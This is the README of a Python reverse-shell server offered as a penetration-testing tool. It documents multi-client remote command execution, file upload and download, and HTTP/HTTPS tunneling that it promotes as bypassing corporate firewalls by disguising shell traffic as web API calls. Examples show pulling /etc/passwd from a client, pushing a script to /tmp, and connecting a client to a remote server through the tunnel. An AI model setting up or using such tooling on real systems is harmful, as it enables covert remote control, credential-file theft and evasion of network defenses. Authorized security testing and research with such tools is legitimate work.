# Advanced Reverse Shell Server with Firewall Bypass

A feature-rich Python reverse shell server with encryption, multi-client support, file transfer, and **firewall bypass capabilities**.

## Features

- ✅ **Firewall Bypass**: HTTP tunneling support for bypassing firewalls
- ✅ **Multi-Client Support**: Handle multiple clients simultaneously
- ✅ **SSL/TLS Support**: Optional encrypted communication
- ✅ **File Transfer**: Download and upload files with integrity checking
- ✅ **Proper Framing**: Uses length-prefixed messages for reliable communication
- ✅ **Interactive Shell**: User-friendly command-line interface
- ✅ **Client Management**: List, switch between, and manage multiple clients
- ✅ **System Information**: Display client system information
- ✅ **Error Handling**: Comprehensive error handling and logging
- ✅ **Command History**: Built-in command history support
- ✅ **Logging**: Detailed logging to file and console

## Installation

### Requirements

No external dependencies required! Uses only Python standard library.

```bash
# Python 3.6+ required
python3 --version
```

## Usage

### Basic Usage

```bash
python3 server.py --host 0.0.0.0 --port 4444
```

### With SSL/TLS

```bash
python3 server.py --host 0.0.0.0 --port 8080 --ssl
```

### With HTTP Tunneling (Firewall Bypass)

```bash
# HTTP tunnel on port 80
python3 server.py --host 0.0.0.0 --port 80 --http-tunnel

# HTTPS tunnel on port 443
python3 server.py --host 0.0.0.0 --port 443 --ssl --http-tunnel --cert cert.pem --key key.pem
```

### With Custom SSL Certificate

```bash
python3 server.py --port 8443 --ssl --cert cert.pem --key key.pem
```

## Command-Line Options

| Option | Short | Description | Default |
|--------|-------|-------------|---------|
| `--host` | `-H` | Host to bind to | `0.0.0.0` |
| `--port` | `-p` | Port to listen on | `4444` |
| `--ssl` | | Enable SSL/TLS encryption | `False` |
| `--cert` | | Path to SSL certificate file | `None` |
| `--key` | | Path to SSL private key file | `None` |
| `--max-clients` | `-m` | Maximum concurrent clients | `10` |
| `--http-tunnel` | | Enable HTTP tunneling support (firewall bypass) | `False` |
| `--http-path` | | HTTP path for tunneling | `/api/data` |

## Interactive Commands

Once connected to a client, you can use these commands:

### Shell Commands

- `<command>` - Execute any command on the client
- `info` - Display client system information
- `exit` - Exit the shell (client stays connected)

### File Transfer

- `download <remote_path> <local_path>` - Download file from client
- `upload <local_path> <remote_path>` - Upload file to client

### Client Management

- `clients` - List all connected clients
- `switch <client_id>` - Switch to a different client
- `help` - Show help message

## Protocol

### Message Format

All messages use a length-prefixed format:
- 4 bytes: Message length (big-endian)
- N bytes: JSON-encoded message data

### Command Types

#### 1. Command Execution

Server sends:
```json
{
  "type": "command",
  "data": "ls -la"
}
```

Client responds:
```json
{
  "type": "result",
  "data": "total 48\ndrwxr-xr-x..."
}
```

#### 2. File Download

Server sends:
```json
{
  "type": "download",
  "data": "/path/to/file.txt"
}
```

Client responds:
```json
{
  "type": "download_result",
  "data": {
    "status": "success",
    "filename": "file.txt",
    "data": "base64_encoded_data...",
    "size": 1024,
    "hash": "md5_hash"
  }
}
```

#### 3. File Upload

Server sends:
```json
{
  "type": "upload",
  "path": "/path/to/destination.txt",
  "file_data": {
    "filename": "source.txt",
    "data": "base64_encoded_data..."
  }
}
```

Client responds:
```json
{
  "type": "upload_result",
  "data": "File uploaded successfully: /path/to/destination.txt (1024 bytes)"
}
```

#### 4. System Information

Server sends:
```json
{
  "type": "system_info",
  "data": ""
}
```

Client responds:
```json
{
  "type": "system_info",
  "data": "{\n  \"hostname\": \"client-pc\",\n  \"platform\": \"Linux\",\n  ...\n}"
}
```

#### 5. Exit

Server sends:
```json
{
  "type": "exit",
  "data": ""
}
```

## Examples

### Example 1: Basic Server

```bash
python3 server.py --host 0.0.0.0 --port 4444
```

### Example 2: Encrypted Server

```bash
python3 server.py --host 0.0.0.0 --port 8443 --ssl
```

### Example 3: HTTP Tunneling (Firewall Bypass)

```bash
# Start server with HTTP tunneling on port 80
python3 server.py --host 0.0.0.0 --port 80 --http-tunnel
```

### Example 4: HTTPS Tunneling (Firewall Bypass)

```bash
# Generate self-signed certificate (if needed)
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes

# Start server with HTTPS tunneling
python3 server.py --port 443 --ssl --http-tunnel --cert cert.pem --key key.pem
```

### Example 5: Custom SSL Certificate

```bash
# Generate self-signed certificate (if needed)
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes

# Start server with certificate
python3 server.py --port 8443 --ssl --cert cert.pem --key key.pem
```

### Example 4: Multiple Clients

```bash
# Start server
python3 server.py --port 4444

# In interactive shell:
Shell@192.168.1.100# clients
# List all connected clients

Shell@192.168.1.100# switch 192.168.1.101:4444
# Switch to different client
```

## File Transfer

### Downloading Files

Download a file from the client:

```
Shell@192.168.1.100# download /etc/passwd ./passwd.txt
File downloaded: ./passwd.txt (1234 bytes, MD5: abc123...)
```

### Uploading Files

Upload a file to the client:

```
Shell@192.168.1.100# upload ./script.sh /tmp/script.sh
File uploaded successfully: /tmp/script.sh (1024 bytes)
```

## Multi-Client Management

The server can handle multiple clients simultaneously:

1. **List Clients**: Use `clients` command to see all connected clients
2. **Switch Client**: Use `switch <client_id>` to switch between clients
3. **Active Client**: Only the active client receives commands

Example:
```
Shell@192.168.1.100# clients
============================================================
CONNECTED CLIENTS
============================================================
1. 192.168.1.100:4444 ACTIVE
   Connected: 2025-12-02 13:30:00
   Last Activity: 2025-12-02 13:35:00
2. 192.168.1.101:4444
   Connected: 2025-12-02 13:31:00
   Last Activity: 2025-12-02 13:34:00
============================================================

Shell@192.168.1.100# switch 192.168.1.101:4444
[+] Switched to client: 192.168.1.101:4444
```

## Error Handling

The server includes comprehensive error handling:

- **Connection Errors**: Graceful handling of client disconnections
- **File Errors**: Permission errors, file not found, etc.
- **Command Errors**: Safe command execution with error capture
- **Network Errors**: Timeout handling, connection reset, etc.

All errors are logged to `server.log` and displayed to the user.

## Logging

The server logs all activities to:

- **Console**: Real-time output
- **File**: `server.log` (in the same directory as the script)

Log levels:
- **INFO**: Normal operations
- **WARNING**: Non-critical issues
- **ERROR**: Critical errors

## SSL/TLS Setup

### Generate Self-Signed Certificate

```bash
openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 365 -nodes
```

### Use with Server

```bash
python3 server.py --port 8443 --ssl --cert cert.pem --key key.pem
```

## Firewall Bypass

### HTTP Tunneling

The server can accept connections through HTTP/HTTPS requests, allowing clients to bypass firewalls that only allow web traffic.

**How it works:**
- Server listens for HTTP POST requests on the specified path
- Client sends shell data in HTTP POST body (base64 encoded)
- Server responds with commands in HTTP response body
- Traffic appears as normal web API communication

**Usage:**
```bash
# Start server with HTTP tunneling
python3 server.py --host 0.0.0.0 --port 80 --http-tunnel

# Client connects via HTTP tunnel
python3 client.py --host server.com --tunnel http --port 80
```

**Benefits:**
- Bypasses firewalls that only allow port 80/443
- Traffic looks like normal web browsing
- Works through most corporate firewalls
- Can use existing web infrastructure

## Security Considerations

⚠️ **IMPORTANT**: This tool is for authorized penetration testing and security research only.

- Only use on systems you own or have explicit written permission to test
- Unauthorized use may be illegal in your jurisdiction
- Always comply with local laws and regulations
- Use SSL/TLS in production environments
- Consider implementing authentication mechanisms
- Keep certificates and keys secure

## Improvements Over Original

The improved version includes:

1. **Multi-Client Support**
   - Handle multiple clients simultaneously
   - Switch between clients
   - Client management commands

2. **Enhanced Protocol**
   - Length-prefixed messages
   - Structured JSON commands
   - Better error reporting

3. **File Transfer Improvements**
   - File integrity checking (MD5 hash)
   - File size reporting
   - Better error messages

4. **Interactive Shell**
   - User-friendly interface
   - Command history
   - Help system

5. **Error Handling**
   - Comprehensive exception handling
   - Detailed logging
   - Graceful error recovery

6. **Code Quality**
   - Object-oriented design
   - Better code organization
   - Type hints and documentation
   - Command-line interface

7. **Fixed Bugs**
   - Fixed typo: `lisetner` → `listener`
   - Better connection handling
   - Proper resource cleanup

## Requirements

- Python 3.6+
- No external dependencies (uses only standard library)

## License

This project is provided as-is for educational and authorized testing purposes.

## Author

Sergios9494

## Contributing

Contributions, issues, and feature requests are welcome!

